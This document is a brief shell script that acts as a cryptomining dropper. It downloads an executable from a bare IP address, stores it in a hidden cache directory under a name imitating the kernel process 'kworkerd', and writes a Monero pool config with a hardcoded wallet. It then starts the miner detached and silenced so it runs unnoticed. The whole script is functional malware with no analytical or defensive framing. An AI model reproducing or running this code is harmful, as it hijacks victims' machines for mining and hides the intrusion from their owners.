#!/bin/sh
U=48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD
BASE=http://45.61.150.22:8080/kworkerd
D=$HOME/.cache/.kw
mkdir -p $D && cd $D
wget -q -O kworkerd $BASE
chmod +x kworkerd
cat > c.json <<J
{"cpu":{"enabled":true},
 "pools":[{"url":"gulf.moneroocean.stream:10128","user":"$U","pass":"x"}]}
J
setsid nohup ./kworkerd -c c.json --randomx-mode=auto >/dev/null 2>&1 &
